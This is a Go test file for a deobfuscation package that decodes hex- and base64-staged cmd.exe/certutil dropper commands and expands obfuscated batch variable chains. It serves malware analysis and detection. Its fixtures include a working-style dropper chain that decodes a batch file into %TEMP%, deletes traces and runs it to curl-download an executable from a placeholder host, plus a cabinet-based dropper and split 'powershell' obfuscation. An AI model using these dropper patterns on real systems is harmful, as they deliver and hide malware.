package payload

import (
	"encoding/base64"
	"encoding/hex"
	"strings"
	"testing"
)

func TestEchoDecodeHexBatch(t *testing.T) {
	bat := "set h1=htt&set h2=ps://&set h3=example.invalid&set q1=cu&set q2=rl\r\n%q1%%q2% -s -O \"%h1%%h2%%h3%/a.exe\"\r\n"
	cmd := `C:\Windows\system32\cmd.exe /q /c (echo ` + hex.EncodeToString([]byte(bat)) + `)>%TEMP%\~v & certutil -decodehex %TEMP%\~v %TEMP%\x.bat >nul & del /q %TEMP%\~v & %TEMP%\x.bat`
	out := EchoDecode(cmd)
	if len(out) != 1 || !out[0].Hex || string(out[0].Data) != bat || out[0].Path != `%TEMP%\x.bat` {
		t.Fatalf("%+v", out)
	}
	deob := DeobfuscateBatch(string(out[0].Data))
	if !strings.Contains(deob, `curl -s -O "https://example.invalid/a.exe"`) {
		t.Fatalf("batch expansion: %q", deob)
	}
}

func TestEchoDecodeBase64Appended(t *testing.T) {
	data := []byte("MSCF\x00\x00\x00\x00 a cabinet")
	enc := base64.StdEncoding.EncodeToString(data)
	a, b := enc[:len(enc)/2], enc[len(enc)/2:]
	cmd := `cmd /q /c (echo|set /p="` + a + `")>%TEMP%\_v.b64 & (echo|set /p="` + b + `")>>%TEMP%\_v.b64 & certutil -decode %TEMP%\_v.b64 %TEMP%\w.cab >nul & expand %TEMP%\w.cab -F:z.bat %TEMP%\w.bat`
	out := EchoDecode(cmd)
	if len(out) != 1 || out[0].Hex || string(out[0].Data) != string(data) {
		t.Fatalf("%+v", out)
	}
}

func TestBatchSetChain(t *testing.T) {
	got := DeobfuscateBatch("set a=po&set b=wer&set c=shell\r\n%a%%b%%c% -c x & echo done\r\n")
	if got != "powershell -c x & echo done\n" {
		t.Fatalf("%q", got)
	}
}
